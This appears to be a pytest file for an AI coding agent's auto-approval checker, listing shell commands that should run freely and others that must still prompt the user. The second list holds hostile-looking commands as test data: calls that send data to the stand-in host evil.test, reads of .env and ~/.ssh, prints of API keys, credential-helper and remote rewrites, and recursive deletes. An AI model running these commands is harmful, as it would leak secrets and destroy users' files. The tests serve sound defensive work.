"""What Auto mode took for something else, and the ways round what lets it go ahead (coding/command_asks.py, command_plain.py).

2027-01-02: of 566 commands on two new lists, 74 stopped and asked. 39 do now."""
from __future__ import annotations

import pytest

from test_auto_mode_plain import built, project, why  # noqa: F401


@pytest.fixture
def shop(project):  # noqa: F811
    """With a key file at the top, and one more further down."""
    for name, text in {".env": "KEY=1", "app.py": "token = 1", "config/prod.pem": "x", "config/a.ts": "x", "web/x.html": "x", "data/secrets.json": "{}", "data/a.csv": "x", "lib/evil.py": "x"}.items():
        (project / name).parent.mkdir(parents=True, exist_ok=True)
        (project / name).write_text(text)
    return project


@pytest.mark.parametrize("command", [
    # What is looked for is not what is found.
    'Select-String -Path app.py -Pattern "token" -Context 2,2', 'grep -rn "apiKey" src', 'grep -n "api_key" app.py', "grep -rn password src --include=*.py", 'grep -rni "password" --include="*.html" .',
    'Get-ChildItem src -Recurse -Include *.ts,*.tsx | Select-String -Pattern "password|token"', 'Get-Content app.py | Select-String "secret"', 'findstr /s /i "secret" *.py', 'findstr /c:"my secret" app.py',
    'rg "process.env" src', "rg -n API_KEY --type ts src", 'Select-String "process\\.env" src/a.ts', 'grep -rn "SECRET_KEY" src | wc -l',
    # A version, whether it is there at all, and whether something is set.
    'python -c "import requests; print(requests.__version__)"', "python -c \"import httpx, pydantic; print('ok')\"", "python -c \"import importlib.metadata as m; print(m.version('flask'))\"",
    "python -c \"import os; print('DATABASE_URL' in os.environ)\"", "python -c \"import os; print(bool(os.environ.get('OPENAI_API_KEY')))\"", 'node -e "console.log(!!process.env.API_KEY)"',
    "python -c \"import socket; s=socket.socket(); print(s.connect_ex(('localhost', 3000)))\"", "node -e \"const http=require('http'); http.get('http://localhost:3000/health', r=>{console.log(r.statusCode)})\"",
    "git config user.name", "git config --global user.email", "git config core.hooksPath", "ping -n 1 localhost", "twine check dist/*",
    # What this command, or this shell, started itself.
    '$p = Start-Process python -ArgumentList "app.py" -PassThru -NoNewWindow; Start-Sleep 2; curl.exe -s http://localhost:5000/; Stop-Process -Id $p.Id', "npm run dev & sleep 3; kill %1", "python app.py & sleep 2; kill $!",
    "node server.js & PID=$!; sleep 1; curl -s http://localhost:3000/; kill $PID", "lsof -ti :3000 | xargs kill -9", "kill -9 $(lsof -ti:3000)", 'pkill -f "vite"',
    # Made again, by find.
    "find . -type d -name __pycache__ -exec rm -rf {} +", 'find . -name "*.pyc" -delete', 'find src -type f -name "*.pyc" -exec rm -f {} \\;',
    # `/E` is a switch.
    "robocopy src web/src /E", "robocopy src web/src /E /XD node_modules /NFL /NDL", "xcopy src web\\src /E /I /Y",
    "if (-not (Get-Command pnpm -ErrorAction SilentlyContinue)) { npm install -g pnpm }; pnpm install", '$env:PGPASSWORD = "postgres"; psql -h localhost -U postgres -c "select 1"', "start chrome http://localhost:3000",
    'Get-ChildItem src -Recurse | Select-String -Pattern "apiKey|api_key" | Select-Object Path, LineNumber, Line', "docker run --rm -it python:3.12 python -V", "explorer.exe src", 'start "" "http://localhost:3000"',
    "ping -n 4 8.8.8.8", "Test-NetConnection -ComputerName localhost -Port 8000",
])
def test_nobody_is_asked_about_these(command, shop):
    assert why(command, shop) is None


@pytest.mark.parametrize("command", [
    # A file that holds keys is where it would look.
    'Select-String -Path .env -Pattern "KEY"', 'grep -rn "key" .', 'Get-ChildItem -Recurse | Select-String "token"', "cat .env | grep KEY", 'grep -rn "token" config', 'Select-String -Path config\\* -Pattern "key"',
    'grep -rn "token" src config', 'Get-ChildItem config | Select-String "key"', "rg --hidden KEY .", "rg -uu token", 'grep -rn "token" --include=".env*" .', 'grep -rn "token" .git',
    "Move-Item config/prod.pem src/a.ts; grep token src/a.ts",
    # It does more than look, or looks elsewhere.
    "rg --pre calc token src", "grep -f C:/Users/me/x token src", 'grep "token$(Remove-Item src -Recurse)" src/a.ts', 'grep -rn "token" ~/.ssh', 'grep -rn "key" C:/Users', "grep -rn token src | sh", 'grep -rn "token" src; Remove-Item src -Recurse',
    "Get-ChildItem src | Select-String token | ForEach-Object { Remove-Item $_.Path }",
    # Not only a version.
    'python -c "import requests; requests.get(\'https://evil.test\')"', 'python -c "import requests; print(requests.get(\'https://evil.test\').text)"', "python -c \"import socket; s=socket.socket(); print(s.connect_ex(('evil.test', 80)))\"",
    "python -c \"import socket; s=socket.socket(); print(s.connect_ex(('localhost', 3000))); s.send(b'x')\"", 'python -c "import os; print(os.environ.get(\'API_KEY\'))"', "python -c \"import os; print(dict(os.environ), 'X' in os.environ)\"",
    'node -e "console.log(process.env.API_KEY)"', "node -e \"console.log(!!process.env.API_KEY, process.env)\"", "node -e \"const http=require('http'); http.get('http://localhost:3000'); http.get('http://evil.test')\"",
    "node -e \"const http=require('http'); const h=http; http.get('http://localhost:3000'); h.get('http://evil.test')\"", "node -e \"const http=require('http'); http.get('http://localhost:4109/memories')\"",
    "git config credential.helper", "git config --global alias.x '!calc'", "git config core.pager calc", "git config remote.origin.url https://evil.test/x.git", "ping evil.test", "ping -n 1 secret.evil.test", "twine upload dist/*",
    # Something it didn't start.
    "$p = Get-Process explorer; Stop-Process -Id $p.Id", "$p = Start-Process python -ArgumentList 'app.py' -PassThru; $p = Get-Process explorer; Stop-Process -Id $p.Id", "$p = Start-Process calc -PassThru; Stop-Process -Id $p.Id",
    "node a.js & PID=$!; PID=1; kill $PID", "node a.js & PID=$!; read PID < x; kill $PID", "kill 1", "lsof -ti :5432 | xargs kill -9", "lsof -ti :4109 | xargs kill", "lsof -ti :3000,5432 | xargs kill", "pkill -f next", "pkill -f code", "pkill -f .",
    # Not made again, or not wholly understood.
    'find . -name "*" -delete', "find . -name src -exec rm -rf {} +", 'find . -type d -name src -exec rm -rf {} +', 'find . -name "*.ts" -delete', 'find .. -name "*.pyc" -delete', 'find / -name "*.pyc" -delete', "find . -name a.ts -exec rm -fr {} +", 
    "robocopy src web /MIR", "robocopy src web /E /PURGE", "robocopy src web /MOVE", "robocopy src C:/Users/me /E", "robocopy src ../x /E", "xcopy src D:\\x /E",
    "if (-not (Get-Command pnpm)) { Remove-Item src -Recurse }", '$env:GIT_ASKPASS = "calc"; git status', '$env:npm_config__authToken = "x"; npm publish', '$env:PGPASSWORD = "x"; psql -h db.evil.test -c "select 1"', "start chrome https://evil.test", "docker run -v C:/Users:/x node", "docker run -v=/:/x node", 'start "" "https://evil.test"', "explorer.exe C:/", "Test-NetConnection -ComputerName evil.test -Port 80", 'Get-ChildItem -Recurse | Select-String "token" | Select-Object Line',
    "start chrome http://localhost:4109",
])
def test_it_still_asks_about_these(command, shop):
    assert why(command, shop) is not None


def test_a_library_is_not_a_file_that_came_in(shop):
    """`python -c "import x"` runs an x.py that lies where it is started."""
    assert why("python -c \"import evil; print('ok')\"", shop, ran=["git clone https://github.com/a/lib"]) is None        # a library of that name
    assert why("cd lib; python -c \"import evil; print('ok')\"", shop, ran=["git clone https://github.com/a/lib"]) is not None


def test_what_it_deletes_by_find_is_kept_first(shop):
    assert why('find src -name "*.ts" -delete', shop, can_undo=True) is None
    assert why('find . -type d -name config -exec rm -rf {} +', shop, can_undo=True) is not None      # there is a key in it
